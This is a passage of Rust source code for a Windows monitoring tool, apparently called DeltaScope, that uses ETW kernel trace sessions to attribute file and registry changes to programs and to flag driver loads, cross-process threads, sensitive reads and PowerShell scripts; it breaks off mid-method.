//! Which program made a change: a real-time event trace session (ETW) on the kernel's process,
//! file and registry providers.
//!
//! Only administrators (and members of the Performance Log Users group) may start one. While it
//! runs, the session remembers which programs wrote each file and registry value, and every
//! process started with its parent: the live monitor names the program behind each change, and an
//! installation can be recorded together with all its child processes.
//!
//! For the live monitor it also follows the DLLs and drivers loaded and the threads started in
//! another process (loads.rs), the files read (reads.rs, an option) and the scripts run, from
//! PowerShell's script block events and the antimalware scans (scripts.rs). What deserves a look
//! there is handed to the monitor as a `Notice`.
//!
//! Events are decoded with the schemas Windows publishes for them (TDH) and their fields are found
//! by name, so that a field added by a later version of Windows does not break the decoding.
//!
//! Limits: a write is tied to its file through the name Windows gives the file when it is first
//! opened, so writes to a file that was already open when the trace started are not attributed.
//! Writes that the system makes later from its cache are made by "System": the program that
//! wrote into the cache is reported instead, when it is known.

use std::cell::RefCell;
use std::collections::{HashMap, HashSet};
use std::ffi::c_void;
use std::io::Write;
use std::mem::{size_of, zeroed};
use std::net::{IpAddr, Ipv4Addr, Ipv6Addr};
use std::ptr::{null, null_mut};
use std::sync::atomic::{AtomicU64, Ordering::Relaxed};
use std::sync::{Arc, Mutex, MutexGuard};
use std::thread::JoinHandle;
use std::time::{Duration, Instant};

use windows_sys::core::GUID;
use windows_sys::Win32::Foundation::{CloseHandle, LocalFree, ERROR_ACCESS_DENIED, ERROR_ALREADY_EXISTS, HANDLE, INVALID_HANDLE_VALUE};
use windows_sys::Win32::Security::Authorization::ConvertSidToStringSidW;
use windows_sys::Win32::Security::{GetTokenInformation, TokenUser, TOKEN_QUERY, TOKEN_USER};
use windows_sys::Win32::Storage::FileSystem::QueryDosDeviceW;
use windows_sys::Win32::System::Diagnostics::Etw::{
    CloseTrace, ControlTraceW, EnableTraceEx2, OpenTraceW, ProcessTrace, PropertyParamCount, PropertyParamLength,
    PropertyStruct, QueryAllTracesW, StartTraceW, TdhGetEventInformation, CONTROLTRACE_HANDLE,
    EVENT_CONTROL_CODE_ENABLE_PROVIDER, EVENT_HEADER_FLAG_32_BIT_HEADER, EVENT_RECORD, EVENT_TRACE_CONTROL_QUERY, EVENT_TRACE_CONTROL_STOP,
    EVENT_TRACE_LOGFILEW, EVENT_TRACE_PROPERTIES, EVENT_TRACE_REAL_TIME_MODE, PROCESSTRACE_HANDLE,
    PROCESS_TRACE_MODE_EVENT_RECORD, PROCESS_TRACE_MODE_REAL_TIME, TRACE_EVENT_INFO, WNODE_FLAG_TRACED_GUID,
};
use windows_sys::Win32::System::Diagnostics::ToolHelp::{
    CreateToolhelp32Snapshot, Process32FirstW, Process32NextW, PROCESSENTRY32W, TH32CS_SNAPPROCESS,
};
use windows_sys::Win32::System::Threading::{
    GetCurrentProcess, OpenProcess, OpenProcessToken, QueryFullProcessImageNameW, PROCESS_QUERY_LIMITED_INFORMATION,
};

use crate::id_access::{Access, Alerts};
use crate::loads::{LoadLog, ThreadFilter};
use crate::netwatch::{NetWatch, Proto};
use crate::reads::ReadLog;
use crate::scripts::{Content, Parts, ScriptLog, Seen};
use crate::win::{self, from_wide, wide};

const PROCESS_PROVIDER: GUID = GUID::from_u128(0x22fb2cd6_0e7b_422b_a0c7_2fad1fd0e716);
const FILE_PROVIDER: GUID = GUID::from_u128(0xedd08927_9cc4_4e65_b970_c2560fb5c289);
const REGISTRY_PROVIDER: GUID = GUID::from_u128(0x70eb4f03_c1de_4f73_a051_33d13d5413bd);
const WMI_PROVIDER: GUID = GUID::from_u128(0x1418ef04_b0b4_4623_bf7e_d74ab47bbdaa);
/// Microsoft-Windows-Kernel-Network: TCP and UDP data sent and received, connections.
const NETWORK_PROVIDER: GUID = GUID::from_u128(0x7dd42a49_5329_4832_8dfd_43d979153a88);
/// Microsoft-Windows-DNS-Client: the names programs look up, and the addresses found.
const DNS_PROVIDER: GUID = GUID::from_u128(0x1c95126e_7eea_49a9_a3fe_a378b03ddb4d);
/// IPv4 and IPv6 events of the network provider
const NETWORK_KEYWORDS: u64 = 0x10 | 0x20;
/// The DNS client's events
const DNS_KEYWORDS: u64 = 0x8000_0000_0000_0000;
/// The network events read: data sent and received (TCP, UDP), connections made and accepted
const NETWORK_EVENTS: [u16; 14] = [10, 11, 12, 13, 15, 26, 27, 28, 29, 31, 42, 43, 58, 59];
/// The DNS events read: a lookup done (with its program), the answer received
const DNS_EVENTS: [u16; 2] = [3008, 3020];
/// Microsoft-Windows-PowerShell: the script blocks PowerShell runs.
const POWERSHELL_PROVIDER: GUID = GUID::from_u128(0xa0c1853b_5c40_4b15_8766_3cf1c58f985a);
/// Microsoft-Antimalware-Scan-Interface: what each antimalware scan (AMSI) saw.
const AMSI_PROVIDER: GUID = GUID::from_u128(0x2a576b87_09a7_520e_c21a_4942f0271d67);
/// Runspace: PowerShell's script block events.
const POWERSHELL_KEYWORDS: u64 = 0x1;
/// The scan events of AMSI.
const AMSI_KEYWORDS: u64 = 0x1;
/// The PowerShell events read: a script block (or part of one) about to run.
const POWERSHELL_EVENTS: [u16; 1] = [4104];
/// The AMSI events read: a scan, with what it saw.
const AMSI_EVENTS: [u16; 1] = [1101];

/// WINEVENT_KEYWORD_PROCESS: process start and stop.
const PROCESS_KEYWORDS: u64 = 0x10;
/// WINEVENT_KEYWORD_THREAD: threads started (ThreadStart, event 3), to see the ones a process
/// starts in another one.
const THREAD_KEYWORDS: u64 = 0x20;
/// WINEVENT_KEYWORD_IMAGE: DLLs, programs and drivers loaded (ImageLoad, event 5).
const IMAGE_KEYWORDS: u64 = 0x40;
/// FILENAME (names of file keys), WRITE, DELETE_PATH, RENAME_SETLINK_PATH, CREATE_NEW_FILE.
const FILE_KEYWORDS: u64 = 0x10 | 0x200 | 0x400 | 0x800 | 0x1000;
/// FILENAME alone: the names of file keys, for the reads when writes are not followed.
const FILE_NAME_KEYWORDS: u64 = 0x10;
/// READ: files read (Read, event 15), the live monitor's option.
const FILE_READ_KEYWORDS: u64 = 0x100;
/// File open requests can identify objects whose FileKey predates tracing.
const FILE_OPEN_KEYWORDS: u64 = 0x80;
/// SetSecurityKey, SetValueKey, DeleteValueKey, CreateKey, OpenKey, DeleteKey. OpenKey gives the
/// name of each key object: the other events often name a key only by its object, or relative to
/// the key it was opened from, and leave the base name empty.
const REGISTRY_KEYWORDS: u64 = 0x4 | 0x100 | 0x200 | 0x1000 | 0x2000 | 0x4000;
/// QueryValueKey, EnumerateValueKey, QueryMultipleValueKey. Only requested with the reads option.
const REGISTRY_READ: u64 = 0x400 | 0x10 | 0x20;
/// Names of registry key objects remembered, per generation (two generations are kept).
const MAX_KEY_NAMES: usize = 100_000;
/// Value names written through keys opened before the trace started, remembered at most.
const MAX_UNNAMED: usize = 50_000;
/// Registry events written by DELTASCOPE_ETW_DUMP, at most.
const MAX_DUMPED: usize = 200_000;
const TRACE_LEVEL_INFORMATION: u8 = 4;
/// PowerShell writes the script blocks that are not suspicious at this level.
const TRACE_LEVEL_VERBOSE: u8 = 5;
/// Notices waiting for the live monitor, at most; more are counted as lost.
const MAX_NOTICES: usize = 10_000;

/// Writes are remembered this long by the live monitor (a recording keeps everything).
const RETENTION: u64 = 5 * 60 * 10_000_000;
/// Programs remembered for each file or registry value.
const WRITERS_PER_PATH: usize = 4;
/// Names of open files remembered at most (they are forgotten when the file is closed).
const MAX_FILE_NAMES: usize = 500_000;
const SESSION_PREFIX: &str = "DeltaScope-";
/// The classic kernel provider of process events (MOF): its start events carry the command line,
/// which the Kernel-Process provider leaves out. Read through a "system logger" session.
const KERNEL_PROCESS_GUID: GUID = GUID::from_u128(0x3d6fa8d0_fe05_11d0_9dda_00c04fd7ba7c);
const EVENT_TRACE_SYSTEM_LOGGER_MODE: u32 = 0x0200_0000;
const EVENT_TRACE_FLAG_PROCESS: u32 = 0x1;
/// Opcode of a process start in the classic kernel events.
const KERNEL_PROCESS_START: u8 = 1;
/// Process id of "System", which also makes the writes Windows delays (cache, mapped files).
pub const SYSTEM_PID: u32 = 4;
/// The program named for the drivers loaded into the kernel.
const KERNEL_PROGRAM: &str = "System";
const INVALID_PROCESSTRACE_HANDLE: u64 = u64::MAX;

// ---------------------------------------------------------------------------------------------
// Public types
// ---------------------------------------------------------------------------------------------

/// A process seen by the trace.
#[derive(Clone, Debug)]
pub struct Process {
    pub pid: u32,
    pub parent: u32,
    /// Full path of the program, or its name when the path could not be read.
    pub image: Arc<str>,
    /// FILETIME (UTC); 0 for the processes already running when the trace started.
    pub started: u64,
    /// FILETIME (UTC) when it ended.
    pub exited: Option<u64>,
}

/// What a trace session follows.
#[derive(Default)]
pub struct TraceOptions {
    pub activity: Option<crate::activity::Tap>,
    /// Remember every write and every process until the trace stops (for a recording);
    /// otherwise only the last few minutes are kept.
    pub keep_all: bool,
    /// Name the programs that write files and registry values.
    pub changes: bool,
    /// Registry identifiers queried by programs, with Registry and Reads enabled.
    pub identifier_reads: bool,
    pub id_alerts: Alerts,
    /// Follow the network activity of each program (see netwatch.rs).
    pub network: bool,
    /// The processes started (live monitor).
    pub procs: Option<Arc<crate::proclog::ProcLog>>,
    /// The DLLs and drivers loaded (live monitor).
    pub loads: Option<Arc<LoadLog>>,
    /// Report the threads a process starts in another one (live monitor).
    pub threads: bool,
    /// The files read (live monitor option).
    pub reads: Option<Arc<ReadLog>>,
    /// The scripts run (live monitor).
    pub scripts: Option<Arc<ScriptLog>>,
    /// Where what deserves a look goes (live monitor).
    pub notices: Option<crossbeam_channel::Sender<Notice>>,
}

/// Something the trace saw that deserves a look: the live monitor makes an event of each.
#[derive(Clone, Debug)]
pub enum Notice {
    /// A driver loaded into the kernel, the first time its path loads while watching.
    Driver { path: Arc<str>, time: u64 },
    /// A DLL whose path deserves a look (`reason`), the first time it loads while watching.
    Dll { pid: u32, program: Arc<str>, path: Arc<str>, reason: &'static str, time: u64 },
    /// A thread started by `creator` in `target`, another process, at the address `start`.
    Thread { creator: u32, creator_image: Arc<str>, target: u32, target_image: Arc<str>, thread: u32, start: u64, time: u64 },
    /// A sensitive file read by a program it does not belong to, the first time.
    Read { pid: u32, program: Arc<str>, path: Arc<str>, kind: crate::reads::Kind, time: u64 },
    /// One observed query, never the contents of the value.
    Identifier {
        pid: u32,
        program: Arc<str>,
        access: Access,
        alert: bool,
        time: u64,
    },
    /// A new script that deserves a look.
    Script(crate::scripts::Script),
}

/// A program that wrote a file or a registry value.
#[derive(Clone, Debug)]
pub struct Actor {
    pub pid: u32,
    pub image: Arc<str>,
    /// FILETIME (UTC) of its last write there.
    pub time: u64,
}

/// The programs as one line, the most recent first: "C:\…\setup.exe (process 1234); …". "System"
/// is left out when a program is known.
pub fn describe(actors: &[Actor]) -> String {
    let real: Vec<&Actor> = actors.iter().filter(|a| a.pid != SYSTEM_PID).collect();
    let list: Vec<&Actor> = if real.is_empty() { actors.iter().collect() } else { real };
    list.iter().map(|a| format!("{} (process {})", a.image, a.pid)).collect::<Vec<_>>().join("; ")
}

/// Added to `describe`'s line when the programs probably made the change.
pub const PROBABLY: &str = " (probably)";

/// The programs of a line made by `describe`, with `PROBABLY` or not: (path, process number).
pub fn programs(line: &str) -> impl Iterator<Item = (&str, Option<u32>)> {
    let line = line.strip_suffix(PROBABLY).unwrap_or(line);
    line.split("; ").map(|p| match p.rsplit_once(" (process ") {
        Some((path, n)) => (path, n.strip_suffix(')').and_then(|n| n.parse().ok())),
        None => (p, None),
    })
}

/// The first program of `describe`'s line as a file name, "+n" for the others: "setup.exe +1".
pub fn short_names(line: &str) -> String {
    let mut list = line.split("; ");
    let first = list.next().unwrap_or("");
    let first = first.rsplit_once(" (process ").map(|x| x.0).unwrap_or(first);
    let name = file_name(first).to_string();
    match list.count() {
        0 => name,
        n => format!("{} +{}", name, n),
    }
}

pub fn file_name(path: &str) -> &str {
    path.rsplit(['\\', '/']).next().unwrap_or(path)
}

// ---------------------------------------------------------------------------------------------
// State filled by the trace
// ---------------------------------------------------------------------------------------------

#[derive(Default)]
struct Writers(Vec<Actor>);

impl Writers {
    fn add(&mut self, pid: u32, image: &Arc<str>, time: u64) {
        if let Some(a) = self.0.iter_mut().find(|a| a.pid == pid && Arc::ptr_eq(&a.image, image)) {
            a.time = a.time.max(time);
            return;
        }
        if self.0.len() >= WRITERS_PER_PATH {
            if let Some(i) = self.0.iter().enumerate().min_by_key(|(_, a)| a.time).map(|(i, _)| i) {
                self.0.remove(i);
            }
        }
        self.0.push(Actor { pid, image: image.clone(), time });
    }
}

/// Name of an open file.
struct FileName {
    /// In upper case (the lookup key of `files`).
    upper: Arc<str>,
    /// As Windows gave it, when the reads are followed.
    path: Option<Arc<str>>,
    /// What it holds, when the reads are followed and it is sensitive.
    kind: Option<crate::reads::Kind>,
}

/// Names of registry key objects ("\REGISTRY\…"), from the OpenKey and CreateKey events. Two
/// generations, so that the names used recently stay when the oldest are forgotten.
#[derive(Default)]
struct KeyNames {
    new: HashMap<u64, Arc<str>>,
    old: HashMap<u64, Arc<str>>,
}

impl KeyNames {
    fn get(&mut self, object: u64) -> Option<Arc<str>> {
        if let Some(n) = self.new.get(&object) {
            return Some(n.clone());
        }
        let n = self.old.remove(&object)?;
        self.insert(object, n.clone());
        Some(n)
    }

    fn insert(&mut self, object: u64, name: Arc<str>) {
        if self.new.len() >= MAX_KEY_NAMES && !self.new.contains_key(&object) {
            self.old = std::mem::take(&mut self.new);
        }
        self.new.insert(object, name);
    }

    fn remove(&mut self, object: u64) {
        self.new.remove(&object);
        self.old.remove(&object);
    }
}

/// The fields of a registry event that DeltaScope reads.
#[derive(Default)]
struct RegEvent {
    id: u16,
    status: u64,
    disposition: u64,
    base_object: u64,
    key_object: u64,
    base_name: String,
    relative_name: String,
    key_name: String,
    value_name: String,
}

impl RegEvent {
    fn read(id: u16, f: &Fields) -> RegEvent {
        RegEvent {
            id,
            status: f.num("Status").unwrap_or(0),
            disposition: f.num("Disposition").unwrap_or(0),
            base_object: f.num("BaseObject").unwrap_or(0),
            key_object: f.num("KeyObject").unwrap_or(0),
            base_name: f.text("BaseName").unwrap_or_default(),
            relative_name: f.text("RelativeName").unwrap_or_default(),
            key_name: f.text("KeyName").unwrap_or_default(),
            value_name: f.text("ValueName").unwrap_or_default(),
        }
    }
}

/// Registry events written as they come, to see what Windows gives in them
/// (DELTASCOPE_ETW_DUMP=<file>).
struct Dump {
    out: std::io::BufWriter<std::fs::File>,
    lines: usize,
}

impl Dump {
    fn open() -> Option<RefCell<Dump>> {
        let path = std::env::var_os("DELTASCOPE_ETW_DUMP")?;
        let mut out = std::io::BufWriter::new(std::fs::File::create(path).ok()?);
        let _ = writeln!(out, "time\tpid\tprogram\tevent\tstatus\tdisposition\tbase object\tkey object\tbase name\trelative name\tkey name\tvalue name\tresolved");
        Some(RefCell::new(Dump { out, lines: 0 }))
    }

    fn write(&mut self, e: &RegEvent, pid: u32, image: &str, time: u64, name: Option<&str>) {
        if self.lines >= MAX_DUMPED {
            return;
        }
        self.lines += 1;
        let _ = writeln!(
            self.out,
            "{}\t{}\t{}\t{}\t{:#x}\t{}\t{:#x}\t{:#x}\t{}\t{}\t{}\t{}\t{}",
            time,
            pid,
            image,
            e.id,
            e.status,
            e.disposition,
            e.base_object,
            e.key_object,
            e.base_name,
            e.relative_name,
            e.key_name,
            e.value_name,
            name.unwrap_or("?")
        );
    }
}

/// "\REGISTRY\…" as Windows gave it, or None for a name relative to another key. Windows sometimes
/// leaves out the first backslash.
fn absolute_key(name: &str) -> Option<String> {
    if name.starts_with('\\') {
        Some(name.to_string())
    } else if starts_with_ci(name, r"REGISTRY\") {
        Some(format!(r"\{}", name))
    } else {
        None
    }
}

fn join_key(base: &str, relative: &str) -> String {
    let relative = relative.trim_matches('\\');
    if relative.is_empty() {
        base.to_string()
    } else {
        format!(r"{}\{}", base.trim_end_matches('\\'), relative)
    }
}

/// The writers of a value of this name (upper case) through a key whose name the trace does not
/// know, when what Windows gave of the key's name ends `key` (upper case, as DeltaScope names
/// keys). `part_needed`: only when Windows gave part of the name.
fn unnamed_writers(unnamed: &HashMap<Box<str>, Writers>, key: &str, value: &str, part_needed: bool) -> Vec<Actor> {
    let mut v: Vec<Actor> = Vec::new();
    for (id, w) in unnamed {
        let Some((val, part)) = id.split_once('\u{1}') else { continue };
        if val != value {
            continue;
        }
        let fits = if part.is_empty() {
            !part_needed
        } else {
            key == part || (key.len() > part.len() && key.ends_with(part) && key.as_bytes()[key.len() - part.len() - 1] == b'\\')
        };
        if fits {
            for a in &w.0 {
                match v.iter_mut().find(|b| b.pid == a.pid && Arc::ptr_eq(&b.image, &a.image)) {
                    Some(b) => b.time = b.time.max(a.time),
                    None => v.push(a.clone()),
                }
            }
        }
    }
    v
}

#[derive(Default)]
struct State {
    /// The latest process with each id (exited ones are kept a while for late events).
    by_pid: HashMap<u32, Process>,
    /// Every process started since the trace began, in order (recordings only).
    history: Vec<Process>,
    /// Upper-case path → its writers.
    files: HashMap<Arc<str>, Writers>,
    /// Upper-case "KEY" or "KEY\u{1}VALUE" → its writers.
    keys: HashMap<Box<str>, Writers>,
    /// Writes through keys whose name is not known (opened before the trace started): upper-case
    /// "VALUE\u{1}PART" → its writers, PART being what Windows gave of the key's name ("" if none).
    unnamed: HashMap<Box<str>, Writers>,
    last_prune: u64,
}

struct Shared {
    state: Mutex<State>,
    keep_all: bool,
    events: AtomicU64,
    /// Time of the most recent event (FILETIME), to know how far the trace has come.
    latest: AtomicU64,
    /// Notices lost because the live monitor did not take them fast enough.
    notices_lost: AtomicU64,
}

impl Shared {
    fn lock(&self) -> MutexGuard<'_, State> {
        self.state.lock().unwrap_or_else(|e| e.into_inner())
    }
}

// ---------------------------------------------------------------------------------------------
// Tracer
// ---------------------------------------------------------------------------------------------

/// A running trace. Dropping it stops the session.
pub struct Tracer {
    shared: Arc<Shared>,
    name: String,
    /// 0 once stopped.
    session: AtomicU64,
    trace: Arc<AtomicU64>,
    thread: Mutex<Option<JoinHandle<()>>>,
    user_sid: String,
    control_set: String,
    /// The network activity per program, when traced
    network: Option<Arc<NetWatch>>,
    /// The second session, that gives the command line of every process started
    kernel: Option<Session>,
    /// Whether PowerShell's script block events and the antimalware scans could be followed
    script_sources: (bool, bool),
    pub wmi_enabled: bool,
    /// Events Windows could not deliver (events, buffers), read at most once a second
    lost: Mutex<(Option<Instant>, u64, u64)>,
}

/// A trace session read by a thread of its own.
struct Session {
    name: String,
    /// 0 once stopped.
    session: AtomicU64,
    trace: Arc<AtomicU64>,
    thread: Mutex<Option<JoinHandle<()>>>,
}

impl Session {
    /// Ends the session. The events still in its buffers are read first (at most a few seconds).
    fn stop(&self) {
        let session = self.session.swap(0, Relaxed);
        if session == 0 {
            return;
        }
        let mut props = Properties::new(&self.name);
        unsafe {
            ControlTraceW(CONTROLTRACE_HANDLE { Value: session }, null(), props.as_mut(), EVENT_TRACE_CONTROL_STOP);
        }
        let thread = self.thread.lock().unwrap_or_else(|e| e.into_inner()).take();
        if let Some(t) = thread {
            let deadline = Instant::now() + Duration::from_secs(3);
            while !t.is_finished() && Instant::now() < deadline {
                std::thread::sleep(Duration::from_millis(10));
            }
            if !t.is_finished() {
                let h = self.trace.load(Relaxed);
                if h != INVALID_PROCESSTRACE_HANDLE {
                    unsafe {
                        CloseTrace(PROCESSTRACE_HANDLE { Value: h });
                    }
                }
            }
            let _ = t.join();
        }
    }
}

/// Starts the session that gives the command line of every process started, into `log`. None when
/// Windows refuses it (it allows only a few such sessions at a time).
fn start_kernel_processes(log: Arc<crate::proclog::ProcLog>) -> Option<Session> {
    let name = format!("{}{}-processes", SESSION_PREFIX, std::process::id());
    let wname = wide(&name);
    let props = || {
        let mut p = Properties::new(&name);
        unsafe {
            (*p.as_mut()).LogFileMode |= EVENT_TRACE_SYSTEM_LOGGER_MODE;
            (*p.as_mut()).EnableFlags = EVENT_TRACE_FLAG_PROCESS;
            (*p.as_mut()).MinimumBuffers = 4;
            (*p.as_mut()).MaximumBuffers = 32;
        }
        p
    };
    let mut session = CONTROLTRACE_HANDLE { Value: 0 };
    let mut p = props();
    let mut err = unsafe { StartTraceW(&mut session, wname.as_ptr(), p.as_mut()) };
    if err == ERROR_ALREADY_EXISTS {
        stop_session(&name);
        p = props();
        err = unsafe { StartTraceW(&mut session, wname.as_ptr(), p.as_mut()) };
    }
    if err != 0 {
        return None;
    }
    let trace = Arc::new(AtomicU64::new(INVALID_PROCESSTRACE_HANDLE));
    let (tx, rx) = crossbeam_channel::bounded::<bool>(1);
    let consumer = KernelConsumer { log, schemas: RefCell::new(HashMap::new()) };
    let (n, t) = (name.clone(), trace.clone());
    let s = Session { name, session: AtomicU64::new(session.Value), trace, thread: Mutex::new(None) };
    match std::thread::Builder::new().name("kernel process trace".into()).spawn(move || consume(n, consumer, t, tx)) {
        Ok(h) => *s.thread.lock().unwrap_or_else(|e| e.into_inner()) = Some(h),
        Err(_) => {
            s.stop();
            return None;
        }
    }
    if !rx.recv_timeout(Duration::from_secs(5)).unwrap_or(false) {
        s.stop();
        return None;
    }
    Some(s)
}

/// Decoding schemas of the kernel's process events by (opcode, version), each read once.
type KernelSchemas = HashMap<(u8, u8), Option<Arc<Schema>>>;

/// Reads the command lines of the kernel's process start events.
struct KernelConsumer {
    log: Arc<crate::proclog::ProcLog>,
    schemas: RefCell<KernelSchemas>,
}

impl Handler for KernelConsumer {
    fn handle(&self, rec: &EVENT_RECORD) {
        let h = &rec.EventHeader;
        if !guid_eq(&h.ProviderId, &KERNEL_PROCESS_GUID) || h.EventDescriptor.Opcode != KERNEL_PROCESS_START {
            return;
        }
        let key = (h.EventDescriptor.Opcode, h.EventDescriptor.Version);
        let cached = self.schemas.borrow().get(&key).cloned();
        let schema = match cached {
            Some(s) => s,
            None => {
                let s = unsafe { event_info(rec) }.map(Arc::new);
                self.schemas.borrow_mut().insert(key, s.clone());
                s
            }
        };
        let Some(schema) = schema else { return };
        let data = if rec.UserData.is_null() || rec.UserDataLength == 0 {
            &[][..]
        } else {
            unsafe { std::slice::from_raw_parts(rec.UserData as *const u8, rec.UserDataLength as usize) }
        };
        let ptr = if h.Flags as u32 & EVENT_HEADER_FLAG_32_BIT_HEADER != 0 { 4 } else { 8 };
        let f = Fields::decode(&schema, data, ptr);
        if let (Some(pid), Some(line)) = (f.num("ProcessId"), f.text("CommandLine")) {
            if !line.trim().is_empty() {
                self.log.command_line(pid as u32, h.TimeStamp as u64, &line);
            }
        }
    }
}

impl Tracer {
    /// Starts a trace session that follows what `o` asks for.
    pub fn start(o: TraceOptions) -> Result<Tracer, String> {
        if !win::is_admin() {
            return Err("only administrators can see which program made each change".into());
        }
        stop_stale_sessions();
        let name = format!("{}{}", SESSION_PREFIX, std::process::id());
        let mut session = CONTROLTRACE_HANDLE { Value: 0 };
        let mut props = Properties::new(&name);
        let wname = wide(&name);
        let mut err = unsafe { StartTraceW(&mut session, wname.as_ptr(), props.as_mut()) };
        if err == ERROR_ALREADY_EXISTS {
            stop_session(&name);
            props = Properties::new(&name);
            err = unsafe { StartTraceW(&mut session, wname.as_ptr(), props.as_mut()) };
        }
        if err == ERROR_ACCESS_DENIED {
            return Err("only administrators can see which program made each change".into());
        }
        if err != 0 {
            return Err(format!("the event trace could not start: {}", win::error_message(err)));
        }
        let shared = Arc::new(Shared {
            state: Mutex::new(State::default()),
            keep_all: o.keep_all,
            events: AtomicU64::new(0),
            latest: AtomicU64::new(win::filetime_now()),
            notices_lost: AtomicU64::new(0),
        });
        let user_sid = current_user_sid().unwrap_or_default();
        let trace = Arc::new(AtomicU64::new(INVALID_PROCESSTRACE_HANDLE));
        let net = o.network.then(|| NetWatch::new(crate::netwatch::Source::Trace));
        if let Some(net) = &net {
            net.set_activity(o.activity.clone());
        }
        let mut tracer = Tracer {
            shared: shared.clone(),
            name: name.clone(),
            session: AtomicU64::new(session.Value),
            trace: trace.clone(),
            thread: Mutex::new(None),
            user_sid: user_sid.clone(),
            control_set: current_control_set(),
            network: net.clone(),
            kernel: None,
            script_sources: (false, false),
            wmi_enabled: false,
            lost: Mutex::new((None, 0, 0)),
        };

        // The consumer first, so that no event is lost between enabling a provider and reading.
        let (tx, rx) = crossbeam_channel::bounded::<bool>(1);
        let consumer = Consumer {
            activity: o.activity.clone(),
            shared,
            devices: device_map(),
            user_sid,
            schemas: RefCell::new(HashMap::new()),
            key_names: RefCell::new(KeyNames::default()),
            id_files: RefCell::new(HashMap::new()),
            identifiers: o.identifier_reads,
            alerts: o.id_alerts,
            machine: win::computer_name(),
            last_alert: RefCell::new(HashMap::new()),
            dump: Dump::open(),
            own_pid: std::process::id(),
            net,
            images: RefCell::new(HashMap::new()),
            procs: o.procs.clone(),
            names: RefCell::new(HashMap::new()),
            windows_dlls: if o.loads.is_some() { crate::loads::windows_dll_names() } else { HashSet::new() },
            kernel_program: Arc::from(KERNEL_PROGRAM),
            loads: o.loads.clone(),
            threads: o.threads.then(|| RefCell::new(ThreadFilter::default())),
            reads: o.reads.clone(),
            read_pids: RefCell::new((u64::MAX, HashMap::new())),
            scripts: o.scripts.clone(),
            parts: RefCell::new(Parts::default()),
            notices: o.notices,
        };
        let thread = std::thread::Builder::new()
            .name("event trace".into())
            .spawn(move || consume(name, consumer, trace, tx))
            .map_err(|e| e.to_string())?;
        *tracer.thread.lock().unwrap_or_else(|e| e.into_inner()) = Some(thread);
        if !rx.recv_timeout(Duration::from_secs(5)).unwrap_or(false) {
            return Err("the event trace could not be read".into());
        }
        let mut process = PROCESS_KEYWORDS;
        if o.loads.is_some() {
            process |= IMAGE_KEYWORDS;
        }
        if o.threads {
            process |= THREAD_KEYWORDS;
        }
        let mut providers = vec![(PROCESS_PROVIDER, process, TRACE_LEVEL_INFORMATION)];
        if o.changes || o.reads.is_some() {
            let mut file = if o.changes { FILE_KEYWORDS } else { FILE_NAME_KEYWORDS };
            if o.reads.is_some() || o.activity.as_ref().is_some_and(|a| a.files) {
                file |= FILE_READ_KEYWORDS;
            }
            if o.identifier_reads {
                file |= FILE_OPEN_KEYWORDS;
            }
            providers.push((FILE_PROVIDER, file, TRACE_LEVEL_INFORMATION));
        }
        if o.changes {
            let keywords = REGISTRY_KEYWORDS | if o.identifier_reads { REGISTRY_READ } else { 0 };
            providers.push((REGISTRY_PROVIDER, keywords, TRACE_LEVEL_INFORMATION));
        }
        if o.identifier_reads {
            // Trace + operational, real-time only. Do not enable a persistent log.
            providers.push((WMI_PROVIDER, 0xc000_0000_0000_0000, TRACE_LEVEL_INFORMATION));
        }
        if o.network {
            providers.extend([(NETWORK_PROVIDER, NETWORK_KEYWORDS, TRACE_LEVEL_INFORMATION), (DNS_PROVIDER, DNS_KEYWORDS, TRACE_LEVEL_INFORMATION)]);
        }
        if o.scripts.is_some() {
            // Script blocks that PowerShell does not find suspicious are verbose
            providers.extend([(POWERSHELL_PROVIDER, POWERSHELL_KEYWORDS, TRACE_LEVEL_VERBOSE), (AMSI_PROVIDER, AMSI_KEYWORDS, TRACE_LEVEL_INFORMATION)]);
        }
        for (guid, keywords, level) in providers {
            let err = unsafe {
                EnableTraceEx2(CONTROLTRACE_HANDLE { Value: session.Value }, &guid, EVENT_CONTROL_CODE_ENABLE_PROVIDER, level, keywords, 0, 0, null())
            };
            if guid_eq(&guid, &WMI_PROVIDER) {
                tracer.wmi_enabled = err == 0;
            } else if guid_eq(&guid, &POWERSHELL_PROVIDER) {
                tracer.script_sources.0 = err == 0;
            } else if guid_eq(&guid, &AMSI_PROVIDER) {
                tracer.script_sources.1 = err == 0;
            } else if err != 0 && !guid_eq(&guid, &DNS_PROVIDER) {
                // Without the DNS client's events, hosts are shown by their address; without
                // PowerShell's or the antimalware scans', fewer scripts are seen
                return Err(format!("a kernel event provider could not be enabled: {}", win::error_message(err)));
            }
        }
        // The command lines of the processes started
        if let Some(log) = o.procs {
            tracer.kernel = start_kernel_processes(log);
        }
        // After enabling the process provider: a process started meanwhile is in both, once.
        let running = running_processes();
        let mut st = tracer.shared.lock();
        for p in running {
            st.by_pid.entry(p.pid).or_insert(p);
        }
        drop(st);
        // The connections already open, that may carry nothing while watching
        if let Some(n) = &tracer.network {
            crate::netwatch::Poller::default().poll(n);
        }
        Ok(tracer)
    }

    /// The network activity per program, when the trace follows it.
    pub fn network(&self) -> Option<Arc<NetWatch>> {
        self.network.clone()
    }

    /// The programs that wrote this file (or created, deleted or renamed it) at or after `since`
    /// (FILETIME, 0 = any time), the most recent first.
    pub fn file_actors(&self, path: &str, since: u64) -> Vec<Actor> {
        let st = self.shared.lock();
        let mut v = st.files.get(path.to_uppercase().as_str()).map(|w| w.0.clone()).unwrap_or_default();
        drop(st);
        finish(&mut v, since);
        v
    }

    /// The programs that wrote this registry value (`value` Some) or created, deleted or secured
    /// this key (`value` None) at or after `since`, the most recent first. `key` as DeltaScope
    /// names keys: "HKLM\…", "HKCU\…", "HKU\…".
    pub fn key_actors(&self, key: &str, value: Option<&str>, since: u64) -> Vec<Actor> {
        let id = key_id(&normalize_user_key(&self.current_control_set(key), &self.user_sid), value);
        let st = self.shared.lock();
        let mut v = st.keys.get(id.as_str()).map(|w| w.0.clone()).unwrap_or_default();
        drop(st);
        finish(&mut v, since);
        v
    }

    /// The programs that created, deleted or wrote anything in this key or below it, at or after
    /// `since`, the most recent first (a service's key, for example).
    pub fn key_tree_actors(&self, key: &str, since: u64) -> Vec<Actor> {
        let key = normalize_user_key(&self.current_control_set(key), &self.user_sid).to_uppercase();
        let below = format!("{}\\", key);
        let value = format!("{}\u{1}", key);
        self.keys_matching(since, |k| k == key || k.starts_with(&below) || k.starts_with(&value))
    }

    /// The programs that wrote a key or value whose upper-case id ("KEY" or "KEY\u{1}VALUE")
    /// matches, at or after `since`, the most recent first.
    pub fn keys_matching(&self, since: u64, matches: impl Fn(&str) -> bool) -> Vec<Actor> {
